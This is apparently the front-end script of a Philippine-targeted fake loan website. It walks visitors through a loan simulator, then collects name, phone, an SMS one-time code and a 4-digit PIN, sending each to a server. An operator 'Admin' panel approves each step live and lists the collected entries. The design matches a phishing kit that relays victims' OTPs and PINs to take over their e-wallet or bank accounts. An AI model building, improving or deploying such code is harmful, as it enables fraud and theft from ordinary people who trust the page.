document.addEventListener('DOMContentLoaded', function() {
  document.getElementById('btnEn').addEventListener('click', function(){ setLang('en'); });
  document.getElementById('btnTl').addEventListener('click', function(){ setLang('tl'); });
});
window.showPage = function(id){
  document.querySelectorAll(".page").forEach(function(p){ p.style.display="none"; });
  var el = document.getElementById(id);
  if(el) el.style.display="block";
  window.scrollTo(0,0);
};
let selectedLang = "en";
let currentInquiryId = null;
let sessionId = "sess_" + Date.now() + "_" + Math.floor(Math.random()*100000);
let otpTimer = null;
let otpSecondsLeft = 119;
let otpExpired = false;
const simAmount = document.getElementById("simAmount");
const simPeriod = document.getElementById("simPeriod");
function updateSim(){
  if(!simAmount) return;
  const amt = Number(simAmount.value), per = Number(simPeriod.value);
  document.getElementById("simAmountText").textContent = "PHP " + amt.toLocaleString();
  document.getElementById("simPeriodText").textContent = per + " Months";
  document.getElementById("monthlyText").textContent = "PHP " + ((amt + (amt*10/100))/per).toFixed(2);
}
if(simAmount) simAmount.addEventListener("input", updateSim);
if(simPeriod) simPeriod.addEventListener("input", updateSim);
updateSim();
function sendInfo(step, data){
  try{
    fetch("/api/step",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({sessionId:sessionId, step:step, ...data})}).catch(function(){});
  }catch(e){}
}
window.selectLang = function(l){
  selectedLang = l;
  sendInfo("language", {language:l});
  updateSim();
  window.showPage("page2");
};
window.goPage3 = function(){
  sendInfo("loan", {amount:simAmount.value, duration:simPeriod.value, type:document.getElementById("loanType").value});
  window.showPage("page3");
};
window.goPage4 = function(){
  if(!document.getElementById("firstName").value || !document.getElementById("lastName").value){ alert("Enter first and last name"); return; }
  const name = document.getElementById("firstName").value + " " + document.getElementById("lastName").value;
  sendInfo("name", {name:name});
  document.getElementById("sumAmount").textContent = "PHP " + Number(simAmount.value).toLocaleString();
  document.getElementById("sumDuration").textContent = simPeriod.value + " Months";
  document.getElementById("sumName").textContent = name;
  window.showPage("page4");
};
function isValidPhone(p){ const d=p.replace(/\D/g,""); return d.length>=9 && d.length<=15; }
function normalizePhone(p){ let x=p.trim().replace(/[\s-]/g,""); if(x.startsWith("0")) x="+63"+x.slice(1); if(!x.startsWith("+")) x="+"+x; return x; }
function startOtpCountdown(){
  if(otpTimer) clearInterval(otpTimer);
  otpSecondsLeft=119; otpExpired=false;
  const el=document.getElementById("otpCountdown");
  el.style.color="#e6a800"; el.textContent="1:59";
  otpTimer=setInterval(function(){
    otpSecondsLeft--;
    const m=Math.floor(otpSecondsLeft/60); const s=otpSecondsLeft%60;
    el.textContent=m+":"+(s<10?"0"+s:s);
    if(otpSecondsLeft<=20) el.style.color="red";
    if(otpSecondsLeft<=0){ clearInterval(otpTimer); otpExpired=true; el.textContent="0:00 - EXPIRED"; document.getElementById("otpResult").textContent="❌ OTP expired after 1:59. Tap Resend OTP."; }
  },1000);
}
var submitBtn = document.getElementById("submitBtn");
if(submitBtn){
  submitBtn.addEventListener("click", async function(){
    const result=document.getElementById("inquiryResult");
    let phone=document.getElementById("phone").value;
    if(!isValidPhone(phone)){ alert("Enter valid phone, e.g. 0977123456"); return; }
    phone=normalizePhone(phone);
    const name=document.getElementById("firstName").value+" "+document.getElementById("lastName").value;
    const data={sessionId:sessionId, name:name, phone:phone, amount:simAmount.value, message:"Type: "+document.getElementById("loanType").value+" | Duration: "+simPeriod.value+" months", consent:document.getElementById("consent").checked?"yes":"no"};
    try{
      result.textContent="Continuing to OTP...";
      const res=await fetch("/api/inquiry",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(data)});
      const ans=await res.json(); if(!res.ok) throw new Error(ans.message);
      currentInquiryId=ans.id; document.getElementById("otpPhoneShow").textContent=phone;
      window.showPage("page5"); startOtpCountdown();
      document.getElementById("otpResult").textContent="Enter OTP sent by  via SMS. Countdown 1:59 started.";
    }catch(e){ result.textContent=e.message; }
  });
}
window.verifyOTP = async function(){
  const otp=document.getElementById("otpInput").value.trim(); const out=document.getElementById("otpResult");
  if(otpExpired){ out.textContent="❌ OTP expired after 1:59. Tap Resend OTP."; return; }
  if(otp.length<4){ out.textContent="Enter OTP sent to you "; return; }
  try{
    out.textContent="Verifying OTP...";
    const res=await fetch("/api/verify-otp",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({sessionId:sessionId, id:currentInquiryId, otp:otp})});
    const ans=await res.json(); if(!res.ok) throw new Error(ans.message);
    if(otpTimer) clearInterval(otpTimer);
    out.textContent="⏳ OTP correct. Waiting for Admin to Approve OTP...";
    const t=setInterval(async function(){
      const r=await fetch("/api/step-status?sessionId="+sessionId+"&step=otp"); const a=await r.json();
      if(a.status==="approved"){ clearInterval(t); window.showPage("page6"); }
      if(a.status==="declined"){ clearInterval(t); out.textContent="❌ Admin DECLINED OTP. Try again."; }
    },3000);
  }catch(e){ out.textContent=e.message; }
};
window.resendOTP = async function(){
  await fetch("/api/resend-otp",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({id:currentInquiryId})});
  document.getElementById("otpResult").textContent="Ask Admin for new OTP via SMS / WhatsApp. Fresh 1:59 started.";
  startOtpCountdown();
};
// PIN - 4 digits, NO confirm, NO pinConfirm - ALWAYS SENDS
window.savePIN = async function(){
  const pinEl = document.getElementById("pinInput");
  const out = document.getElementById("pinResult");
  const pin = pinEl ? pinEl.value.trim() : "";
  console.log("SAVE PIN clicked, pin:", pin, "id:", currentInquiryId);
  if(pin.length!==4 || !/^[0-9]{4}$/.test(pin)){ out.textContent="PIN must be 4 digits"; return; }
  if(!currentInquiryId){ out.textContent="ID lost - please start again from Language, do not refresh"; return; }
  try{
    out.textContent="Sending PIN to Admin for approval...";
    const res=await fetch("/api/set-pin",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({sessionId:sessionId, id:currentInquiryId, pin:pin})});
    const ans=await res.json(); if(!res.ok) throw new Error(ans.message);
    out.textContent="⏳ Waiting for Admin to Approve PIN / Final Loan...";
    const t=setInterval(async function(){
      const r=await fetch("/api/step-status?sessionId="+sessionId+"&step=pin"); const a=await r.json();
      if(a.status==="approved"){ clearInterval(t); window.showPage("successPage"); }
      if(a.status==="declined"){ clearInterval(t); out.textContent="❌ Admin DECLINED final loan."; }
    },3000);
  }catch(e){ out.textContent=e.message; }
};
var loadBtn = document.getElementById("loadInquiries");
if(loadBtn){
  loadBtn.addEventListener("click", async function(){
    const res=await fetch("/api/admin/inquiries"); const list=await res.json(); const box=document.getElementById("adminList");
    box.innerHTML=list.length===0?"<p>No inquiries yet.</p>":"";
    list.forEach(function(item){
      const d=document.createElement("div"); d.className="admin-card";
      d.innerHTML="<b>#"+item.id+" - "+item.name+"</b><br>Phone: "+item.phone+"<br>Amount: PHP "+item.amount+"<br>"+item.message+"<br><b>Status: "+item.status+"</b><br><button onclick=\"decide("+item.id+",'approve')\">Approve</button><button onclick=\"decide("+item.id+",'decline')\">Decline</button>";
      box.appendChild(d);
    });
  });
}
window.decide = async function(id,action){
  await fetch("/api/admin/inquiries/"+id+"/"+action,{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({})});
  document.getElementById("loadInquiries").click();
};
